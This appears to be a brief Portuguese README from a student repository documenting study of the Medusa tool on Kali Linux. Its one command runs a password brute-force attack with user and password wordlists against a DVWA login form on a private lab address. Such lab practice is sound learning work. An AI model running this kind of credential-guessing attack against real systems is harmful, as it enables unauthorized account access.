# dio-medusa
Documentacao do estudo do medusa no kali linux

##Comandos usados

medusa -h 192.168.0.206 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6


